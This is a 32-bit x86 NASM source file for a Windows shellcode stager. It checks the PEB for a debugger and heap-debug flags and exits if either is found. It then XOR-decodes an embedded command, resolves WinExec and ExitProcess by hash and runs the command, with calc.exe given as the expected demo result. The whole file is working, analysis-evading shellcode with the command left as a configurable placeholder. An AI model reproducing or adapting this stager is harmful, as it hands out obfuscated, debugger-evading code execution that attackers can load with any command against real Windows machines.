; stager_hash: anti-debug gate, XOR-decoded command, API hashing, WinExec.
; Expected: workstation -> spawns calc.exe; debugged preset -> exits early.
bits 32
start:
    cld
    xor eax, eax
    mov eax, [fs:eax+0x30]      ; PEB
    movzx ecx, byte [eax+2]     ; PEB.BeingDebugged
    test ecx, ecx
    jnz bail
    test byte [eax+0x68], 0x70  ; PEB.NtGlobalFlag heap-debug flags
    jnz bail
    jmp get_data
got_data:
    pop esi                     ; esi -> encoded command
    mov edi, esi
    mov ecx, CMD_LEN
decode:
    lodsb
    xor al, XOR_KEY
    stosb
    loop decode
    sub edi, CMD_LEN            ; edi -> decoded command
    push HASH_WINEXEC
    call find_api
    test eax, eax
    jz bail
    push 1
    push edi
    call eax                    ; WinExec(cmd, SW_SHOWNORMAL)
bail:
    push HASH_EXITPROCESS
    call find_api
    push 0
    call eax                    ; ExitProcess(0)
%include "inc/resolve.inc"
get_data:
    call got_data
    db ENCODED_CMD
